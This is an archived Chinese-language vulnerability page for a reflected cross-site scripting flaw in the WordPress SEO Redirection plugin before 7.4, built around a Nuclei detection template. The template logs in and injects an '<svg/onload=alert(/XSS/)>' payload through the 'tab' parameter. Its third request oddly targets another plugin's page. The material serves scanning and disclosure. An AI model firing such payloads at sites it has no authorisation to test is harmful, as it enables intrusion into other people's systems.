---
title: 'seo-redirection-xss: WordPress SEO Redirection <7.4 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress SEO Redirection
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/seo-redirection-xss.yaml
biupoc_url: https://poc.biu.life/ti/4vn8ueYUhNmOW6s3nVLtTNc7KlHAT0rRkbNrWb_O_jH88CixjgYqCEeK_PTIDNVDBWJvKr740hPRR3fzsSpewIZnwR2hXbAZlXa6tGunQSQ7wOrSVGs9jARL
references:
- https://wpscan.com/vulnerability/b694b9c0-a367-468c-99c2-6ba35bcf21ea/
- https://wpscan.com/plugin/seo-redirection/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/seo-redirection/seo-redirection-plugin-301-redirect-manager-63-reflected-cross-site-scripting
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-seo-redirection-301-redirect-manager-cross-site-scripting-6-3/
- https://seguridadwp.es/vulnerabilidades-wp/2021/03/cve-2021-24187-seo-redirection-xss-29568a52
- https://wordpress.org/plugins/seo-redirection/
---

# seo-redirection-xss: WordPress SEO Redirection <7.4 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4vn8ueYUhNmOW6s3nVLtTNc7KlHAT0rRkbNrWb_O_jH88CixjgYqCEeK_PTIDNVDBWJvKr740hPRR3fzsSpewIZnwR2hXbAZlXa6tGunQSQ7wOrSVGs9jARL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress SEO Redirection
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress SEO Redirection 7.4 does not escape the tab parameter before outputting it back in JavaScript code, leading to a reflected cross-site scripting vulnerability.

## PoC

```yaml
id: seo-redirection-xss

info:
  name: WordPress SEO Redirection <7.4 - Cross-Site Scripting
  author: DhiyaneshDK
  severity: medium
  description: |
    WordPress SEO Redirection 7.4 does not escape the tab parameter before outputting it back in JavaScript code, leading to a reflected cross-site scripting vulnerability.
  remediation: Fixed in version 7.4.
  reference:
    - https://wpscan.com/vulnerability/b694b9c0-a367-468c-99c2-6ba35bcf21ea
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 3
  tags: wordpress,xss,wp-plugin,authenticated,wpscan,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        POST /wp-admin/options-general.php?page=seo-redirection.php&tab=cutom HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        tab=%3C%2Fscript%3E%3Csvg%2Fonload%3Dalert%28%2FXSS%2F%29%3E
      - |
        GET /wp-admin/admin.php?page=wpda_duplicate_post_menu HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "</script><svg/onload=alert(/XSS/)>"
          - "settings_page_seo-redirection"
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100bea55721b4672e0ff8ae589741cd80681fc42be148d4b3f97a8df133e1064463022013e2444c658ebd0c2673db686453a9ec0d1ce29342231aafaba68f0cbc3118e6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seo-redirection-xss-wordpress-seo-redirection-7-4-cross-site-scripting.yaml`](../../pocs/2025/2025_seo-redirection-xss-wordpress-seo-redirection-7-4-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/seo-redirection-xss.yaml
- https://wpscan.com/vulnerability/b694b9c0-a367-468c-99c2-6ba35bcf21ea/
- https://wpscan.com/plugin/seo-redirection/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/seo-redirection/seo-redirection-plugin-301-redirect-manager-63-reflected-cross-site-scripting
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-seo-redirection-301-redirect-manager-cross-site-scripting-6-3/
- https://seguridadwp.es/vulnerabilidades-wp/2021/03/cve-2021-24187-seo-redirection-xss-29568a52
- https://wordpress.org/plugins/seo-redirection/
